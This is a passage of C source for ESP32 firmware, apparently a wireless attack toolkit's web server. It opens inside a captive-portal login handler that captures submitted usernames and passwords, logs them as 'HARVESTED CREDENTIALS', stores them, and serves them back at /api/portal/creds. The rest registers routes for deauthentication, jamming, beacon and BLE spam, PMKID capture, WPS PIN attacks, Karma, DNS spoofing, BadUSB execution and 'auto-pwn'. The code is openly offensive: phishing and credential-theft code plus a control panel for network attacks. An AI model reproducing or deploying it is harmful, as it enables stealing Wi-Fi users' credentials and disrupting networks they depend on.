    cJSON *user = cJSON_GetObjectItem(root, "username");
    cJSON *pass = cJSON_GetObjectItem(root, "password");
    if (user && pass && cJSON_IsString(user) && cJSON_IsString(pass)) {
      ESP_LOGW(TAG, "🔥🔥 HARVESTED CREDENTIALS - User: [%s] Password: [%s]",
               user->valuestring, pass->valuestring);

      if (s_stolen_count < MAX_STOLEN_CREDS) {
        strncpy(s_stolen_creds[s_stolen_count].username, user->valuestring, 63);
        strncpy(s_stolen_creds[s_stolen_count].password, pass->valuestring, 63);
        s_stolen_count++;
      }
    }
    cJSON_Delete(root);
  }

  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

/* GET /api/portal/creds */
static esp_err_t api_portal_creds(httpd_req_t *req) {
  cJSON *arr = cJSON_CreateArray();
  for (int i = 0; i < s_stolen_count; i++) {
    cJSON *obj = cJSON_CreateObject();
    cJSON_AddStringToObject(obj, "username", s_stolen_creds[i].username);
    cJSON_AddStringToObject(obj, "password", s_stolen_creds[i].password);
    cJSON_AddItemToArray(arr, obj);
  }
  return send_json(req, arr);
}

/* ═══════════════ SPIFFS INIT ════════════════════════════════════════ */
static esp_err_t init_spiffs(void) {
  ESP_LOGI(TAG, "Initializing SPIFFS...");

  esp_vfs_spiffs_conf_t conf = {
      .base_path = "/spiffs",
      .partition_label = "storage",
      .max_files = 8,
      .format_if_mount_failed = true,
  };

  esp_err_t ret = esp_vfs_spiffs_register(&conf);
  if (ret != ESP_OK) {
    ESP_LOGE(TAG, "Failed to initialize SPIFFS (%s)", esp_err_to_name(ret));
    return ret;
  }

  size_t total = 0, used = 0;
  esp_spiffs_info("storage", &total, &used);
  ESP_LOGI(TAG, "SPIFFS: total=%d, used=%d", (int)total, (int)used);

  return ESP_OK;
}

/* ═══════════════ SERVER INIT ════════════════════════════════════════ */
esp_err_t web_server_init(void) {
  /* Initialize SPIFFS for serving web files */
  ESP_ERROR_CHECK(init_spiffs());

  httpd_config_t config = HTTPD_DEFAULT_CONFIG();
  config.max_uri_handlers = 64;
  config.stack_size = 8192;
  config.uri_match_fn = httpd_uri_match_wildcard;

  ESP_LOGI(TAG, "Starting HTTP server on port %d...", config.server_port);

  esp_err_t ret = httpd_start(&s_server, &config);
  if (ret != ESP_OK) {
    ESP_LOGE(TAG, "Failed to start server: %s", esp_err_to_name(ret));
    return ret;
  }

  /* ── Static file routes ──────────────────────────────────── */
  httpd_uri_t uri_root = {
      .uri = "/", .method = HTTP_GET, .handler = root_handler};
  httpd_uri_t uri_css = {
      .uri = "/style.css", .method = HTTP_GET, .handler = css_handler};
  httpd_uri_t uri_js = {
      .uri = "/app.js", .method = HTTP_GET, .handler = js_handler};
  httpd_uri_t uri_portal = {
      .uri = "/portal.html", .method = HTTP_GET, .handler = portal_handler};

  httpd_register_uri_handler(s_server, &uri_root);
  httpd_register_uri_handler(s_server, &uri_css);
  httpd_register_uri_handler(s_server, &uri_js);
  httpd_register_uri_handler(s_server, &uri_portal);

  /* ── API routes ──────────────────────────────────────────── */
  httpd_uri_t api_routes[] = {
      {.uri = "/api/system/info",
       .method = HTTP_GET,
       .handler = api_system_info},
      {.uri = "/api/wifi/scan", .method = HTTP_GET, .handler = api_wifi_scan},
      {.uri = "/api/ble/scan", .method = HTTP_GET, .handler = api_ble_scan},
      {.uri = "/api/packets/stats",
       .method = HTTP_GET,
       .handler = api_packets_stats},
      {.uri = "/api/packets/start",
       .method = HTTP_POST,
       .handler = api_packets_start},
      {.uri = "/api/packets/stop",
       .method = HTTP_POST,
       .handler = api_packets_stop},
      {.uri = "/api/packets/download",
       .method = HTTP_GET,
       .handler = api_packets_download},
      {.uri = "/api/deauth/start",
       .method = HTTP_POST,
       .handler = api_deauth_start},
      {.uri = "/api/deauth/stop",
       .method = HTTP_POST,
       .handler = api_deauth_stop},
      {.uri = "/api/deauth/status",
       .method = HTTP_GET,
       .handler = api_deauth_status},
      {.uri = "/api/beacon/start",
       .method = HTTP_POST,
       .handler = api_beacon_start},
      {.uri = "/api/beacon/stop",
       .method = HTTP_POST,
       .handler = api_beacon_stop},
      {.uri = "/api/beacon/status",
       .method = HTTP_GET,
       .handler = api_beacon_status},
      {.uri = "/api/probes/stats",
       .method = HTTP_GET,
       .handler = api_probes_stats},
      {.uri = "/api/probes/start",
       .method = HTTP_POST,
       .handler = api_probes_start},
      {.uri = "/api/probes/stop",
       .method = HTTP_POST,
       .handler = api_probes_stop},
      {.uri = "/api/probes/clear",
       .method = HTTP_POST,
       .handler = api_probes_clear},
      {.uri = "/api/probes/status",
       .method = HTTP_GET,
       .handler = api_probes_status},
      {.uri = "/api/system/clients",
       .method = HTTP_GET,
       .handler = api_system_clients},
      {.uri = "/api/system/mac/randomize",
       .method = HTTP_POST,
       .handler = api_mac_randomize},
      {.uri = "/api/system/reboot",
       .method = HTTP_POST,
       .handler = api_system_reboot},
      {.uri = "/api/settings", .method = HTTP_GET, .handler = api_settings_get},
      {.uri = "/api/settings",
       .method = HTTP_POST,
       .handler = api_settings_set},
      {.uri = "/api/portal/login",
       .method = HTTP_POST,
       .handler = api_portal_login},
      {.uri = "/api/portal/creds",
       .method = HTTP_GET,
       .handler = api_portal_creds},

      /* PMKID Capture APIs */
      {.uri = "/api/pmkid/start",
       .method = HTTP_POST,
       .handler = api_pmkid_start},
      {.uri = "/api/pmkid/stop",
       .method = HTTP_POST,
       .handler = api_pmkid_stop},
      {.uri = "/api/pmkid/status",
       .method = HTTP_GET,
       .handler = api_pmkid_status},
      {.uri = "/api/pmkid/clear",
       .method = HTTP_POST,
       .handler = api_pmkid_clear},

      /* BLE Spam APIs */
      {.uri = "/api/blespam/start",
       .method = HTTP_POST,
       .handler = api_blespam_start},
      {.uri = "/api/blespam/stop",
       .method = HTTP_POST,
       .handler = api_blespam_stop},
      {.uri = "/api/blespam/status",
       .method = HTTP_GET,
       .handler = api_blespam_status},

      /* IDS API */
      {.uri = "/api/ids/status", .method = HTTP_GET, .handler = api_ids_status},

      /* Auto-Pwn APIs */
      {.uri = "/api/autopwn/start",
       .method = HTTP_POST,
       .handler = api_autopwn_start},
      {.uri = "/api/autopwn/stop",
       .method = HTTP_POST,
       .handler = api_autopwn_stop},
      {.uri = "/api/autopwn/status",
       .method = HTTP_GET,
       .handler = api_autopwn_status},

      /* HID BadUSB APIs */
      {.uri = "/api/hid/execute",
       .method = HTTP_POST,
       .handler = api_hid_execute},
      {.uri = "/api/hid/status", .method = HTTP_GET, .handler = api_hid_status},

      /* WiFi Karma APIs */
      {.uri = "/api/karma/start",
       .method = HTTP_POST,
       .handler = api_karma_start},
      {.uri = "/api/karma/stop",
       .method = HTTP_POST,
       .handler = api_karma_stop},
      {.uri = "/api/karma/status",
       .method = HTTP_GET,
       .handler = api_karma_status},

      /* WiFi Jammer APIs */
      {.uri = "/api/jammer/start",
       .method = HTTP_POST,
       .handler = api_jammer_start},
      {.uri = "/api/jammer/stop",
       .method = HTTP_POST,
       .handler = api_jammer_stop},
      {.uri = "/api/jammer/status",
       .method = HTTP_GET,
       .handler = api_jammer_status},

      /* Rogue AP Detector APIs */
      {.uri = "/api/rogueap/scan",
       .method = HTTP_POST,
       .handler = api_rogueap_scan},
      {.uri = "/api/rogueap/stop",
       .method = HTTP_POST,
       .handler = api_rogueap_stop},
      {.uri = "/api/rogueap/results",
       .method = HTTP_GET,
       .handler = api_rogueap_results},

      /* WPS PIN Attack APIs */
      {.uri = "/api/wps/start",
       .method = HTTP_POST,
       .handler = api_wps_start},
      {.uri = "/api/wps/stop",
       .method = HTTP_POST,
       .handler = api_wps_stop},
      {.uri = "/api/wps/status",
       .method = HTTP_GET,
       .handler = api_wps_status},

      /* DNS Spoofing APIs */
      {.uri = "/api/dns/rules",
       .method = HTTP_GET,
       .handler = api_dns_rules_get},
      {.uri = "/api/dns/rules",
       .method = HTTP_POST,
       .handler = api_dns_rules_add},
      {.uri = "/api/dns/rules/delete",
       .method = HTTP_POST,
       .handler = api_dns_rules_delete},
      {.uri = "/api/dns/log",
       .method = HTTP_GET,
       .handler = api_dns_log_get},
      {.uri = "/api/dns/log/clear",
       .method = HTTP_POST,
       .handler = api_dns_log_clear},

      /* System Power Off API */
      {.uri = "/api/system/poweroff",
       .method = HTTP_POST,
       .handler = api_system_poweroff},
  };

  for (int i = 0; i < sizeof(api_routes) / sizeof(api_routes[0]); i++) {
    httpd_register_uri_handler(s_server, &api_routes[i]);
  }

  /* Catch-all wildcard for captive portal redirects must be registered last */
  httpd_uri_t uri_catch_all = {
      .uri = "/*", .method = HTTP_GET, .handler = captive_redirect_handler};
  httpd_register_uri_handler(s_server, &uri_catch_all);

  ESP_LOGI(TAG, "HTTP server started successfully");
  ESP_LOGI(TAG, "Web UI available at http://192.168.4.1");

  return ESP_OK;
}
